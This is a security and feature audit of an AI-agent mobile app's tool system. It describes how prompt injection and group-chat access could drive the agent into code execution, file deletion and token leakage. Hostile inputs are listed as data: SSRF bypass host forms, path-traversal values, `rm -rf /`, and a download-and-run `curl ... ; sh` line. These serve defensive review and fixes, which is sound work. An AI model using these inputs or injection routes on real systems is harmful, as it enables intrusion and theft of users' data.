# FlutterClaw audit: tool system and app services

Date 2026-12-26. Paths are relative to `/home/user/flutterclaw` unless stated. Hermes paths are relative to `/home/user/nousresearch/hermes-agent`. Nothing in the repo or reference repos was modified. Experiments ran in `/home/user/lab/fc-tools-services/` (`app/test/dump_schemas_test.dart`, `app/test/bugs_test.dart`, `ssrf_test.dart`, `imap_test.dart`, `fix_test.dart`, `schemas.json`).

Evidence labels: **[verified]** = reproduced by running code; unlabelled = read in source.

Not covered: providers, OAuth provider logins, Gemini Live, native sandbox internals, channel and gateway protocol (only where they decide who can reach tools).

## 0. Summary, ranked by user impact

1. **Strangers can drive the whole agent.** Telegram and Discord group messages skip the allowlist, and there is no per-surface tool policy and no approval step (S0).
2. **Prompt injection reaches code execution and secrets.** `mcp_server_add` spawns any process on Android (S8), `spreadsheet_*` reads and writes any app file (S2), `skill_remove` can delete workspace content (S2b), `oauth_token` hands bearer tokens to the model (S6).
3. **Advertised features do not work:** device status is mock data, camera images are destroyed, Android reminders never fire, Android Health cannot request permission, email and OAuth cannot be configured (and IMAP fails anyway), subagent results never arrive, routes never fire, disabling a skill does not persist, one bundled skill is not shipped, Streamable HTTP MCP is broken for SSE-responding servers (section 8).
4. **Cost, latency, battery:** 112 tools = about 22,000 tokens of schema on every request before MCP [verified]. Hermes keeps a small core and defers the rest.
5. **Background behaviour is inconsistent:** Android's service isolate has its own reduced registry; automations exist only while the main isolate lives.
6. **Store risk:** Google Play forbids autonomous planning/execution through the Accessibility API (S9), which is exactly the `ui_*` design.

## 1. Tool inventory

Token figures are `chars/4` of each serialised `{"type":"function","function":{name,description,parameters}}`, produced by instantiating 112 tool classes [verified]. 113 `Tool` subclasses exist; the 113th is `McpProxyTool`. All 112 are registered on **both** platforms; `lib/tools` contains zero `Platform.isAndroid/isIOS` checks [verified].

Legend. Plat: A = Android, i = iOS. Risk: R0 read-only harmless, R1 local state write, R2 reads private data, R3 external side effect or exfiltration path (+ = high), R4 code/device control, destructive or persistent. BG: Y works from the Android service isolate or headless; M only while the main isolate is alive; N needs foreground UI; Y* needs live accessibility service and main isolate; stub = returns nothing useful in the isolate. "Y" in the BG column for Android means the tool is in the isolate registry (`lib/core/runtime/isolate_runtime.dart` `_buildToolRegistry`): `read_file, write_file, edit_file, list_dir, append_file, web_search, http_request, memory_*, session_status, sessions_list, run_shell_command, message`. iOS suspends the app, so BG on iOS is only what the silent-audio keep-alive preserves.

| Tool | File:line (lib/tools/) | Params (* = required) | Tok | Plat | Permission | Risk | BG | Verdict / overlap |
|---|---|---|---|---|---|---|---|---|
| read_file | fs_tools:73 | path* | 68 | A+i | - | R2 | Y | FIX: no offset/limit, symlinked-parent escape (S3). Keep in core |
| write_file | fs_tools:121 | path*, content* | 93 | A+i | - | R1 | Y | FIX: symlink escape, no read-before-overwrite. Keep in core |
| edit_file | fs_tools:175 | path*, old_string*, new_string* | 121 | A+i | - | R1 | Y | FIX: replaces first match only, no uniqueness check |
| list_dir | fs_tools:245 | path* | 70 | A+i | - | R0 | Y | OK. MERGE into read_file |
| append_file | fs_tools:294 | path*, content* | 91 | A+i | - | R1 | Y | MERGE into write_file(mode=append) |
| memory_search | memory_tools:28 | query* | 90 | A+i | - | R2 | Y | FIX: substring OR, no cap, ignores MEMORY.md-root. MERGE into memory/session_search |
| memory_get | memory_tools:121 | daily | 74 | A+i | - | R2 | Y | MERGE (already injected into system prompt) |
| memory_write | memory_tools:181 | content* | 100 | A+i | - | R1 | Y | REPLACE with Hermes-style memory(add/replace/remove) |
| web_search | web_tools:25 | query*, count | 91 | A+i | network | R3 | Y | OK-ish: DDG HTML scraping default; Perplexity stub. Wrap output as untrusted |
| web_fetch | web_tools:228 | url*, max_chars, headless | 159 | A+i | network | R3 | M | FIX: SSRF (S1), untrusted wrapping |
| web_image_search | web_tools:440 | query*, count | 122 | A+i | network | R3 | N | Uses headless browser; API fallback unreachable. MERGE into web_search(type=image) |
| http_request | http_tools:22 | url*, method, headers, query_params, body, content_type, verify_ssl, timeout_seconds, max_response_chars, follow_redirects | 488 | A+i | network | R3+ | Y | FIX: SSRF, verify_ssl=false exposed to model, unbounded body (S1) |
| web_browse | headless_browser_tool:395 | action* + 43 more (url, selector, script, file_path, ...) | 1813 | A+i | network | R3+ | N | SPLIT and FIX: 1 tool / ~40 actions; S5 |
| run_shell_command | sandbox_tools:21 | command*, timeout_ms, working_dir | 718 | A+i | - | R4 | Y | Sandboxed; 2.9k-char description; logs output; approval |
| spreadsheet_read | spreadsheet_tools:27 | path*, offset, limit, has_header | 223 | A+i | - | R2 | M | CRITICAL path traversal (S2) |
| spreadsheet_write | spreadsheet_tools:171 | path*, columns, rows*, mode | 222 | A+i | - | R4 | M | CRITICAL path traversal (S2) |
| pdf | pdf_tool:28 | pdf, pdfs, prompt, pages, model | 249 | A+i | - | R2/R3 | M | FIX: reads ANY absolute path and uploads it; unchecked redirects; stale fallback model ids |
| image_generate | image_gen_tools:22 | prompt*, size, quality, model | 184 | A+i | provider key | R3 | M | OK; returns expiring URL only, image not saved. Defer |
| tts | tts_tool:17 | text*, mode, language | 180 | A+i | - | R0 | M | OK. Defer |
| set_live_voice | live_voice_tool:14 | voice_name* | 263 | A+i | - | R1 | M | Move to Settings; defer |
| media_play | media_tools:13 | url*, title, artist | 143 | A+i | - | R1 | M | OK |
| media_control | media_tools:77 | action*, position_seconds, volume | 159 | A+i | - | R1 | M | OK. Merge with media_play |
| camera_take_photo | camera_tools:19 | save_to_gallery, max_width, max_height | 150 | A+i | camera | R2 | N | BROKEN: base64 in text result (S11) |
| camera_record_video | camera_tools:82 | max_duration_seconds | 102 | A+i | camera, mic | R2 | N | OK (returns path) |
| scan_qr | qr_tools:20 | source | 137 | A+i | camera / photos | R2 | N | OK; QR text is untrusted |
| open_external_uri | workspace_pick_tools:29 | uri* | 268 | A+i | - | R3 | N | FIX: http URL open is exfil channel; needs approval |
| pick_file_to_workspace | workspace_pick_tools:91 | subdir | 102 | A+i | system picker | R2 | N | OK |
| pick_image_to_workspace | workspace_pick_tools:153 | subdir | 93 | A+i | system picker | R2 | N | OK |
| device_status | device_tools:16 | - | 46 | A+i | - | R0 | M | STUB: hard-coded mock values (device_tools.dart:30-35). P0 fix |
| send_notification | device_tools:54 | title*, body*, session_key | 237 | A+i | notifications | R1 | M | OK; session routing wrong (current session key) |
| schedule_reminder | device_tools:134 | title*, body*, datetime*, id | 183 | A+i | notifications; Android exact alarm | R1 | Y (OS) | BROKEN on Android (no receiver / SCHEDULE_EXACT_ALARM) |
| cancel_reminder | device_tools:225 | id* | 76 | A+i | - | R1 | M | OK. Merge into reminders(action) |
| clipboard_read | device_tools:261 | - | 61 | A+i | - | R2 | N | OK; privacy-sensitive, needs approval from channels |
| clipboard_write | device_tools:290 | text* | 70 | A+i | - | R1 | N | OK |
| share_content | device_tools:325 | text*, subject | 116 | A+i | - | R3 | N | OK (user confirms in share sheet) |
| get_location | location_tools:12 | accuracy | 125 | A+i | location | R2 | M | OK. Align with Hermes mobile_location |
| health_status | health_tools:46 | - | 79 | A+i | HealthKit / HC | R0 | M | Merge into get_health_data |
| get_health_data | health_tools:136 | types*, start_date*, end_date*, max_results | 499 | A+i | HealthKit / Health Connect | R2 | M | BROKEN on Android (setup); OK iOS |
| calendar_list_events | calendar_tools:17 | start_date*, end_date*, calendar_id | 161 | A+i | calendar | R2 | M | OK; device_calendar 4.3.3 unmaintained since 2024-09 |
| calendar_create_event | calendar_tools:116 | title*, start_date*, end_date*, calendar_id, location, description, reminder_minutes | 233 | A+i | calendar | R3 | M | OK; needs approval from channels |
| contacts_search | contacts_tools:14 | query* | 181 | A+i | contacts | R2 | M | FIX: loads all contacts per search |
| contacts_create | contacts_tools:101 | first_name*, last_name, phones, emails, company, notes | 257 | A+i | contacts | R3 | M | OK. Merge with update |
| contacts_update | contacts_tools:238 | id*, first_name, last_name, phones, emails, company, notes | 268 | A+i | contacts | R3 | M | OK; needs approval |
| email_send | email_tools:19 | to*, subject*, body*, account_id, cc, bcc, html | 230 | A+i | account config | R3+ | M | DEAD: no UI/tool to add an account or password; default 587+ssl wrong |
| email_read | email_tools:122 | account_id, folder, limit, search, since | 227 | A+i | account config | R2 | M | DEAD + BROKEN IMAP client |
| email_folders | email_tools:229 | account_id | 79 | A+i | account config | R2 | M | DEAD + BROKEN IMAP client |
| oauth_authorize | oauth_tools:20 | connection_id* | 150 | A+i | - | R3 | N | DEAD: no way to create a connection; embedded WebView OAuth |
| oauth_token | oauth_tools:91 | action, connection_id | 144 | A+i | - | R3+ | M | REMOVE: returns bearer token to the LLM (S6) |
| run_shortcut | shortcut_tools:65 | name*, input, timeout_seconds | 186 | iOS (registered on A too) | - | R4 | N | Gate to iOS; approval |
| ui_check_permission | ui_automation_tools:20 | - | 110 | A | accessibility | R0 | Y* | Play policy (S9). Merge into ui(action) |
| ui_request_permission | ui_automation_tools:50 | - | 111 | A | accessibility | R1 | N | merge |
| ui_tap | ui_automation_tools:83 | x*, y* | 128 | A | accessibility | R4 | Y* | approval; merge |
| ui_swipe | ui_automation_tools:125 | x1*, y1*, x2*, y2*, duration_ms | 222 | A | accessibility | R4 | Y* | merge |
| ui_type_text | ui_automation_tools:183 | text* | 128 | A | accessibility | R4 | Y* | approval; merge |
| ui_find_elements | ui_automation_tools:227 | query, by | 243 | A | accessibility | R2 | Y* | merge |
| ui_click_element | ui_automation_tools:279 | query*, by | 185 | A | accessibility | R4 | Y* | approval; merge |
| ui_screenshot | ui_automation_tools:334 | - | 121 | A (i: own app) | accessibility | R2 | Y* | Image invisible to OpenAI-compatible providers (S11) |
| ui_global_action | ui_automation_tools:405 | action* | 146 | A | accessibility | R4 | Y* | merge |
| ui_launch_app | ui_automation_tools:449 | package, search | 242 | A | QUERY_ALL_PACKAGES | R4 | Y* | merge |
| ui_launch_intent | ui_automation_tools:506 | action, uri, type, package, extras | 549 | A | - | R4 | Y* | Arbitrary intents + extras; approval |
| ui_list_apps | ui_automation_tools:590 | search, launchable_only | 147 | A | QUERY_ALL_PACKAGES | R2 | Y* | Play restricted permission |
| ui_app_intents | ui_automation_tools:633 | package* | 175 | A | QUERY_ALL_PACKAGES | R0 | Y* | merge |
| ui_batch_actions | ui_automation_tools:677 | actions*, delay_ms | 621 | A | accessibility | R4 | Y* | Duplicates the other ui_* tools |
| ui_ask_user | ui_automation_tools:910 | question*, options, input_type | 440 | A | SYSTEM_ALERT_WINDOW | R0 | Y* | MERGE into a cross-platform clarify tool |
| ui_status | ui_automation_tools:1044 | text* | 163 | A | SYSTEM_ALERT_WINDOW | R0 | Y* | Replace with host-driven status |
| message | message_tool:36 | channel*, target*, text, action, target_message_id, emoji, participant_id, from_me | 386 | A+i | channel config | R3+ | M (Y) | FIX: sends to any channel/chat without approval |
| channel_sessions | message_tool:165 | channel | 130 | A+i | - | R2 | M | Lists chat ids across channels; scope to owner |
| session_status | session_tools:26 | session_key | 70 | A+i | - | R0 | stub | Stub in Android service isolate |
| sessions_list | session_tools:67 | limit | 58 | A+i | - | R2 | stub | Output keys do not match model (empty); stub in isolate. MERGE |
| agents_list | agent_tools:19 | - | 71 | A+i | - | R0 | M | MERGE into agents(action) |
| agent_send | agent_tools:85 | target_agent_id*, message*, label | 216 | A+i | - | R1 | M | BROKEN routing; MERGE with sessions_send |
| agent_messages | agent_tools:208 | mark_as_read | 102 | A+i | - | R0 | M | Effectively always empty. REMOVE |
| sessions_send | agent_tools:272 | sessionKey*, message*, timeoutSeconds | 204 | A+i | - | R1 | M | Overlaps agent_send; timeout does not cancel |
| sessions_spawn | subagent_tools:48 | task*, agent_id, label, model, runTimeoutSeconds | 412 | A+i | - | R4 | M | BROKEN: results never delivered (D1) |
| sessions_yield | subagent_tools:216 | message | 108 | A+i | - | R0 | M | BROKEN (waits for a message that never comes) |
| subagents | subagent_tools:271 | action, target, message | 185 | A+i | - | R1 | M | Wrong parent key for non-webchat sessions |
| sessions_history | subagent_tools:457 | sessionKey, limit | 124 | A+i | - | R2 | M | Reads ANY session (cross-user leak) |
| agent_create | agent_management_tools:39 | name*, emoji, model, vibe, system_prompt | 346 | A+i | - | R1 | M | Admin; defer, owner-only |
| agent_update | agent_management_tools:172 | agent_id*, name, emoji, model, vibe, system_prompt | 232 | A+i | - | R1 | M | Admin; can rewrite system_prompt (persistence). Approval |
| agent_delete | agent_management_tools:318 | agent_id*, confirm* | 169 | A+i | - | R4 | M | Admin; confirm is model-supplied, not a user approval |
| agent_switch | agent_management_tools:436 | agent_id* | 88 | A+i | - | R1 | M | Admin |
| cron_create | cron_tools:26 | name*, task*, cron_expression, interval_minutes, run_at, repeat | 476 | A+i | notifications | R4 | M | Timer only; does not fire when app is killed/suspended |
| cron_list | cron_tools:188 | - | 59 | A+i | - | R0 | M | MERGE cron_* into cronjob(action) |
| cron_delete | cron_tools:240 | id* | 66 | A+i | - | R1 | M | merge |
| cron_update | cron_tools:290 | id*, enabled, task | 117 | A+i | - | R1 | M | merge; does not recompute next run |
| automation_create | automation_tools:23 | name*, description, event_type, source_pattern, payload_field, operator, value, task*, chain_rule_id | 582 | A+i | - | R4 | M | No UI; only geofence/watcher/cron events exist. Merge |
| automation_list | automation_tools:182 | - | 52 | A+i | - | R0 | M | merge |
| automation_delete | automation_tools:230 | id* | 73 | A+i | - | R1 | M | merge |
| automation_update | automation_tools:280 | id*, name, enabled, task, event_type, source_pattern, payload_field, operator, value, chain_rule_id | 285 | A+i | - | R1 | M | merge |
| route_create | routing_tools:23 | name*, from_channel*, to_channel*, to_chat_id*, filter_text | 325 | A+i | - | R3 | - | DEAD: no channelMessage events are ever published |
| route_list | routing_tools:142 | - | 59 | A+i | - | R0 | - | DEAD |
| geofence_create | geofence_tools:22 | name*, latitude*, longitude*, radius_meters | 251 | A+i | location (always) | R2 | M | Foreground stream only, not native geofencing |
| geofence_list | geofence_tools:124 | - | 52 | A+i | - | R0 | M | merge |
| geofence_delete | geofence_tools:174 | id* | 68 | A+i | - | R1 | M | merge |
| geofence_update | geofence_tools:224 | id*, name, enabled, radius_meters | 137 | A+i | - | R1 | M | merge |
| watch_create | watcher_tools:22 | name*, type*, target*, interval_minutes | 295 | A+i | - | R3 | M | FIX: no SSRF check, reads any file path (S4) |
| watch_list | watcher_tools:135 | - | 50 | A+i | - | R0 | M | merge |
| watch_delete | watcher_tools:188 | id* | 66 | A+i | - | R1 | M | merge |
| watch_update | watcher_tools:238 | id*, name, enabled, interval_minutes | 138 | A+i | - | R1 | M | merge |
| watch_check | watcher_tools:323 | id* | 77 | A+i | - | R3 | M | merge |
| action_center_add | action_center_tools:23 | title*, body*, type, priority, source | 251 | A+i | - | R1 | M | No UI consumes the items |
| action_center_list | action_center_tools:123 | status, limit | 115 | A+i | - | R0 | M | merge/remove |
| action_center_read | action_center_tools:202 | id* | 78 | A+i | - | R1 | M | merge/remove |
| action_center_dismiss | action_center_tools:260 | id* | 75 | A+i | - | R1 | M | merge/remove |
| skill_search | skill_tools:92 | query* | 107 | A+i | network | R3 | M | OK. Defer |
| skill_install | skill_tools:157 | url*, confirm, use_adapted | 297 | A+i | network | R4 | M | FIX: slug handling, no scan, model-supplied confirm (S7) |
| skill_create | skill_tools:326 | name*, description*, instructions*, emoji, user_invocable | 267 | A+i | - | R4 | M | Persistent system-prompt write; approval |
| skill_list | skill_tools:428 | - | 60 | A+i | - | R0 | M | Keep as skills_list |
| skill_remove | skill_tools:470 | name* | 90 | A+i | - | R4 | M | CRITICAL: name ".." deletes workspace content (S2b) |
| mcp_server_list | mcp_management_tools:27 | - | 76 | A+i | - | R0 | M | Merge |
| mcp_server_add | mcp_management_tools:81 | name*, transport*, url, token, command, args, env | 367 | A+i | - | R4 | M | CRITICAL: model can add exec/URL server (S8). Owner-only UI |
| mcp_server_remove | mcp_management_tools:231 | name_or_id* | 107 | A+i | - | R4 | M | approval |
| mcp_{server}_{tool} | mcp_proxy_tool:28 | server-defined (raw) | var | A+i | server token | R3+ | M | FIX: name/size limits, untrusted output (M section) |

### 1.1 Token budget

| Group | Tools | Tokens |
|---|---|---|
| ui_* | 16 | 3,731 |
| cron/automation/geofence/watch/route/action_center | 23 | 3,747 |
| device, PIM, email, health, media, pickers | 27 | 4,984 |
| agents/sessions/subagents | 14 | 2,385 |
| web_browse (one tool) | 1 | 1,813 |
| skills + mcp management | 8 | 1,371 |
| file core | 4 | 352 |
| memory | 3 | 264 |
| web search/fetch | 2 | 250 |
| **All 112** | 112 | **about 21,970** (87,885 chars) |

On top of the schemas, every request also carries: full bodies of enabled skills (four bundled files, about 7.8k chars, about 2k tokens), on Android the UI-automation guide (`lib/core/agent/agent_loop.dart:152-300`, roughly 1.4k tokens), and workspace files up to a 150k-char cap. `agent_loop.dart:2008` puts `DateTime.now().toIso8601String()` (microseconds) in the Runtime section near the start of the system prompt; with Anthropic's single system `cache_control` (`lib/core/providers/anthropic_provider.dart:352-357`) this invalidates the cached prefix on every request. Fix: date only in the system prompt; put the time in the latest user turn.

### 1.2 Overlaps and duplicates

- `agent_send` / `sessions_send` / `sessions_spawn`; `agents_list` / `sessions_list` / `subagents`.
- `cron_*`, `schedule_reminder`, `automation_*`, `watch_*`, `geofence_*`, `route_*`: six schedulers/trigger systems, 23+ tools.
- `ui_batch_actions` re-implements `ui_tap/swipe/click/type/global/launch_*`.
- `web_search` / `web_image_search`; `web_fetch` / `http_request` / `web_browse`.
- `run_shortcut`, `open_external_uri`, `ui_launch_intent` all open URIs.
- `action_center_*` / `send_notification`.
- `SecurityService` duplicates `SecureKeyStore`.

### 1.3 Two registries (architecture defect)

`lib/core/app_providers.dart:334` (main isolate, 112 tools, hooks, MCP, skills) and `lib/core/runtime/isolate_runtime.dart` (Android foreground service, 13 tools, no hooks, no MCP, `session_status` returns null, `sessions_list` returns `[]`). The same Telegram message gets different capabilities depending on which isolate serves it. Build one `ToolCatalog.build(ToolContext)` used by both, with availability decided per tool.

Related wiring bugs:
- `app_providers.dart:639` `currentSessionKey()` always returns `webchat:<activeAgent>`; `agent_send`, `sessions_spawn`, `subagents`, `sessions_history`, `sessions_send`, `send_notification` therefore attribute Telegram/Discord calls to the in-app session. `agent_loop.dart:677,1203` already injects `args['__session_key']`; only `session_status` and `web_browse` read it. Replace the mutable argument hack with a typed `ToolContext` parameter.
- `lib/tools/registry.dart:364-381`: 3-minute timeout does not cancel the underlying work; the streaming path has no timeout and skips post-tool hooks.
- `registry.dart` `_maybeTruncateResult` (about line 395): errors are never truncated, and any content containing the literal `[... TOOL RESULT TRUNCATED ...]` (for example a hostile web page) bypasses truncation. It also uses `agents.defaults.modelName`, not the active model.

## 2. Comparison with Hermes toolsets and progressive disclosure

| Aspect | Hermes (source) | FlutterClaw today |
|---|---|---|
| Grouping | Named toolsets, per-platform bundles; `tools/toolsets.py:33` `_HERMES_CORE_TOOLS`; `apps/docs/content/en/reference/toolsets-reference.md` | Flat list, sorted by name (`registry.dart:453`) |
| Deferral | `tool_search(queries,limit)`, `tool_describe(names)`, `tool_call(calls)`; on by default; curated defer list; MCP/plugin tools auto-deferred (`apps/docs/content/en/user-guide/features/tool-search.md`) | `registerHidden/promoteTools/tickTTL` exist (`registry.dart:183-210`) and are never called |
| Availability | Capability-gated tools only appear when backend/credential exists | Email, OAuth, health, UI tools always advertised, configured or not |
| Untrusted surfaces | `hermes-webhook` = `web_search, web_extract, vision_analyze, clarify` only | Every channel gets everything |
| Injection marking | `agent/tool_dispatch_helpers.py:661-787` wraps `web_*`, `browser_*`, `mcp_*` output in `<untrusted_tool_result>` and neutralises the delimiter | Raw text |
| Approval | `tools/approval.py`; per-server trust and spend limits for MCP | Regex scanner only |
| CRUD shape | One tool per domain with `action` (`cronjob_manage`, `delegate_task`, `memory`) | One tool per verb |
| Phone capabilities | `mobile_*` contract of 16 tools with per-agent grants, async `mobile_request_result` (`reference/tools-reference.md:142-163`) | Local-only tools |

### 2.1 Proposed toolsets

Eager core (target at most 3,500 tokens of schema plus at most 2,000 of deferred-tool listing, versus about 22,000 today):

| Eager tool | Replaces |
|---|---|
| `read_file` (offset, limit; lists directories) | read_file, list_dir |
| `write_file` (mode: overwrite or append) | write_file, append_file |
| `patch` (old_string, new_string, replace_all; unique match) | edit_file |
| `search_files` (new) | none |
| `web_search` (type: web or image) | web_search, web_image_search |
| `web_extract` | web_fetch |
| `memory` | memory_write, memory_get |
| `skill_view` | prompt-stuffed skill bodies |
| `clarify` (cross-platform native sheet) | ui_ask_user |
| `tool_search`, `tool_describe`, `tool_call` | new |

Deferred toolsets (discoverable only when available):

| Toolset | Tools | Gate |
|---|---|---|
| `device` | device_status, location, clipboard, share, open_uri, pick_file, camera, scan_qr | foreground for pickers/camera |
| `pim` | calendar(action), contacts(action), reminder(action) | permission grantable |
| `health` | health(action) | platform setup present |
| `email` | email(action) | account configured |
| `comms` | message, channel_sessions | a channel configured; owner-only |
| `automation` | cronjob(action), automation(action: rules, watchers, geofences) | owner-only |
| `delegation` | delegate_task(action: spawn, list, steer, stop) | |
| `browser` | browser_navigate/snapshot/interact/screenshot (split web_browse, about 4 tools) | |
| `terminal` | terminal (sandbox) | sandbox ready |
| `media` | image_generate, tts, media, pdf, spreadsheet | keys where needed |
| `phone_control` | ui(action, actions[]) single tool | Android, sideload flavour, accessibility on |
| `admin` | agent(action), skill_manage, mcp list | owner in app only; no `mcp add` for the model |
| `mcp-<server>` | dynamic | always deferred |

Surface policy: in-app owner = all; paired Hermes/OpenClaw client = all minus `admin`, approvals relayed to the client; allowlisted DM = core + explicitly enabled toolsets; group or unknown = `web_search, web_extract, clarify`; cron = no `phone_control`, no interactive tools, approvals refused.

For Hermes "user device" mode, implement one `DeviceCapability` layer and expose it three ways: local tools, the Hermes `mobile_*` contract, and OpenClaw `node.invoke` commands. Permissions, grants and audit then live in one place.

### 2.2 Code skeleton

```dart
enum ToolRisk { safe, localWrite, privateRead, external, control }
enum Surface { appOwner, pairedClient, dm, group, cron }

class ToolContext {
  final String sessionKey;
  final Surface surface;
  final bool foreground;
  final CancellationToken cancel;
  final Future<bool> Function(ApprovalRequest) approve;
}

abstract class Tool {
  String get name;
  String get toolset;
  ToolRisk get risk => ToolRisk.safe;
  bool get eager => false;
  bool get untrustedOutput => false;
  bool isAvailable(ToolContext ctx) => true;
  Future<ToolResult> execute(Map<String, dynamic> args, ToolContext ctx);
}
```

`ToolResult` needs typed content parts (`text`, `image(path or bytes, mime)`, `file`) instead of one string, so providers can place images correctly.

Deferred catalog: BM25 over name + description + parameter names; listing budget `min(5% of context, 4000 tokens)`; the `tool_call` bridge must unwrap before policy, hooks and approval so they see the real tool name (Hermes does this). Keep the eager tool array byte-stable within a session for prompt caching. OpenClaw has the same mechanism (`/home/user/openclaw/openclaw/src/agents/tool-search*.ts`) if a second reference is useful.

## 3. Security review

No tool has a user-approval step. The only gate is `lib/services/security_scanner.dart` (regexes over all arguments). It is not a boundary: `rm -rf /` alone is not chained so it is not matched by the chained pattern (`security_scanner.dart:71-73`), `curl x -o f; sh f` passes, while legitimate documents containing `eval(` or `<script` can be refused. Keep it as a hint, not a control.

### S0. CRITICAL: group messages bypass the allowlist; `/unsafe` is global
- `lib/channels/telegram.dart:216-219` runs `_checkDmPolicy` only `if (!isGroup)`. The mention filter at `:210` needs `botUsername`, which is never passed by any caller [verified by grep], so **every message from any member of any group the bot is in** drives the agent. `lib/channels/discord.dart:236-240` has the same DM-only check. (Signal/WhatsApp groups not audited.)
- `/unsafe` is handled for any sender that reaches `chatCommandHandler` (`telegram.dart:222`, `core/agent/chat_commands.dart:96`, `:597-615`) and flips a registry-wide flag (`registry.dart:145-150`, bypass at `:241`), so one chat disables scanning for all sessions.
- Fix: group policy `disabled | allowlist | mention`, default disabled; sender allowlist applied to groups; group surface gets the safe toolset; slash commands that change security are owner-in-app only; remove persistent unsafe mode.

### S1. HIGH: SSRF guard is string-only and redirects are unchecked
`lib/services/ssrf_guard.dart:16-75`; callers `http_tools.dart:110`, `web_tools.dart:281`, `headless_browser_tool.dart:594,855`.
- [verified] Redirect followed: a 302 to `127.0.0.1` returns the local body with a default `HttpClient`. `http_request` sets `followRedirects: true` (`http_tools.dart:121-136`); Dio in web tools and PDF does the same.
- [verified] No DNS resolution: any public name that resolves to a private address passes (also DNS rebinding).
- [verified] Filter lets through: `localhost.`, `foo.localhost`, `127.1`, `2130706433`, `0x7f000001`, `0177.0.0.1`, `0`, `[::ffff:127.0.0.1]`, `[::ffff:7f00:1]`, `100.100.100.100` (CGNAT/Tailscale), `[64:ff9b::a9fe:a9fe]` (NAT64 of 169.254.169.254). On this Linux host Dart refused to resolve the numeric shorthand forms; whether bionic/Darwin resolve them was not tested.
- `http_tools.dart:81,118,209` lets the **model** set `verify_ssl:false`. Remove the parameter. Response bodies are buffered without a size limit.
- Browser: only the initial URL of `navigate` is checked; redirects, `click`, `js`, subresources and history are not.
- Why it matters here: the app's own gateway listens on localhost:18789, and the phone is on the user's LAN.

Fix: one `SafeHttpClient` for every agent-initiated request; check at connect time.
```dart
client.connectionFactory = (uri, proxyHost, proxyPort) async {
  final addrs = await InternetAddress.lookup(uri.host);
  if (addrs.isEmpty || addrs.any(isBlockedAddress)) throw SsrfBlocked(uri);
  final task = await Socket.startConnect(addrs.first, uri.port); // pin the checked IP
  if (uri.scheme != 'https') return task;
  return ConnectionTask.fromSocket(
      task.socket.then((s) => SecureSocket.secure(s, host: uri.host)), task.cancel);
};
```
`isBlockedAddress` must work on `rawAddress` bytes: unwrap IPv4-mapped and NAT64, block 0/8, 10/8, 100.64/10, 127/8, 169.254/16, 172.16/12, 192.168/16, 198.18/15, multicast/reserved, ::1, fc00::/7, fe80::/10. Reference: `utils/url_safety.py` (CGNAT at :94-96, redirect re-validation noted at :10). Allow LAN only through an explicit owner setting. In the WebView use `shouldOverrideUrlLoading` and `shouldInterceptRequest` (the latter is Android only; on iOS use content blockers).

### S2. CRITICAL: path traversal in spreadsheet tools [verified]
`lib/tools/spreadsheet_tools.dart:142-146`: absolute paths are returned as-is, relative paths are concatenated without normalising. `spreadsheet_read {"path":"../config.json"}` returned a secret planted outside the workspace; `spreadsheet_write` with an absolute path overwrote it. Real targets: config (channel tokens, MCP bearer tokens), transcripts, auth profiles.
Fix: call `resolveWithinWorkspace` like the fs tools. Same rule for `pdf` (`services/pdf_service.dart:88-97`, any path, bytes uploaded to the LLM provider), `web_browse.upload_file` (`headless_browser_tool.dart:1372-1379`, any path injected into an arbitrary web page), `watch_create type=file` (`services/watcher_service.dart:319-332`), `media_play`.

### S2b. CRITICAL: `skill_remove` with name `..` [verified]
Skill name comes from frontmatter (`services/skills_service.dart:309-311`), removal is `Directory('$ws/skills/$name').delete(recursive: true)` (`:518-524`). A downloaded `SKILL.md` with `name: ..` loads as skill `..`; `skill_remove ".."` deleted the entire `skills/` directory and then threw; which other workspace entries go first depends on directory enumeration order (in the test filesystem the others survived). `name: ../..` targets higher ancestors. `parseClawHubSlug` (`tools/skill_tools.dart:24-49`) returns `..` unchanged, and `installSkillFromContent` (`skills_service.dart:501-505`) joins it unvalidated.
Fix: identity = directory name; require `^[a-z0-9]+(-[a-z0-9]+)*$`, 1-64 chars; reject mismatch with frontmatter `name`; assert `p.isWithin(skillsDir, target)` before delete.

### S3. HIGH: symlinked parent escapes the workspace in fs tools [verified]
`lib/tools/fs_tools.dart:17-57`: when the target does not exist the check falls back to the logical path, so `write_file link/new.txt` wrote outside through `workspace/link`. Also rejects legitimate names like `..foo`. Whether the sandbox can create such links in the workspace depends on its mounts (not audited). Tested replacement [verified on 9 cases]:
```dart
Future<String?> resolveWithinWorkspace(String root, String target) async {
  final ws = await Directory(root).resolveSymbolicLinks();
  var cur = p.normalize(p.isAbsolute(target) ? target : p.join(ws, target));
  final tail = <String>[];
  while (await FileSystemEntity.type(cur, followLinks: false) == FileSystemEntityType.notFound) {
    tail.insert(0, p.basename(cur));
    final parent = p.dirname(cur);
    if (parent == cur) return null;
    cur = parent;
  }
  final String real;
  try {
    real = await File(cur).resolveSymbolicLinks();
  } on FileSystemException {
    return null; // dangling or looping link
  }
  final full = p.joinAll([real, ...tail]);
  return (full == ws || p.isWithin(ws, full)) ? full : null;
}
```
Also add a `read_file` size cap with offset/limit.

### S4. HIGH: watcher fetches anything
`services/watcher_service.dart:146,310-317`: no SSRF check, no timeout on the body, no size limit; `:319-332` reads any path. Changes publish events that can start agent runs (`automation_create`), so it is also an injection trigger.

### S5. HIGH: headless browser
`lib/tools/headless_browser_tool.dart`: `upload_file` arbitrary file (S2); `get_cookies` (`:822-840`) returns httpOnly session cookies to the model; `js` and `inject_script` (`:1552`) arbitrary; selector escaping only replaces `'` (backslash breaks out); errors return the Dart stack trace (`:579`); anti-detection script (`:126`, injected at `:1751`) is a terms-of-service and store-review liability; user-agent strings are Chrome 124 / iOS 17.4 (`:334-340`).
Fix: split the tool; remove cookie dump and arbitrary upload; approval for `js`, submit on authenticated origins; `JSON.encode` every interpolated value (or `callAsyncJavaScript` with arguments); drop stealth; accessibility-style snapshot with element refs instead of CSS selectors (Hermes and OpenClaw pattern).

### S6. CRITICAL (once OAuth is reachable): tokens to the model
`lib/tools/oauth_tools.dart:158-161` returns `Bearer <token>` as the tool result, so it is sent to the LLM provider and stored in the JSONL transcript. `:72` echoes the first 10 characters. Fix: delete `oauth_token get`; `http_request` takes `auth_connection_id` and the client injects the header only for that connection's allowed hosts, after redirects too. Use the system browser (ASWebAuthenticationSession / Custom Tabs) with PKCE; Google rejects embedded WebViews.

### S7. HIGH: skills supply chain
- No security scan; the only check is an LLM "mobile compatibility" prompt over the untrusted content, which may also rewrite it. `confirm` is a model-supplied argument, not a user action.
- Enabled skill bodies go straight into the system prompt; XML attributes are unescaped (`skills_service.dart:337-346`).
